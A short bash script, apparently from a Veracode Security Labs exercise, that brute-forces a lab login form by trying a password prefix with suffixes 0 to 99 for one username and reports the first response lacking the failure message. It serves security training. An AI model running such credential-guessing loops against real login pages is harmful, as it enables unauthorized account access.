#!/usr/bin/env bash

: "${VIRTUAL_HOST:?Set VIRTUAL_HOST to your lab hostname}"
: "${BASE_PASSWORD:?Set BASE_PASSWORD to the password prefix}"
TARGET="https://${VIRTUAL_HOST}/login"

for ((suffix = 0; suffix <= 99; suffix++)); do
    i="${BASE_PASSWORD}${suffix}"
    if ! response=$(curl --silent --show-error --fail --location --max-redirs 10 \
        --header "Origin: https://securitylabs.veracode.com" \
        --data-urlencode "username=KevinIsCool" \
        --data-urlencode "password=$i" \
        "$TARGET"); then
        printf 'Login request failed; stopping without declaring a match.\n' >&2
        exit 1
    fi

    if [[ $response != *'Incorrect username or password'* ]]; then
        printf 'Inconclusive response for candidate: %s\n%s\n' "$i" "$response"
        exit 1
    fi
done

printf 'No inconclusive responses found.\n'
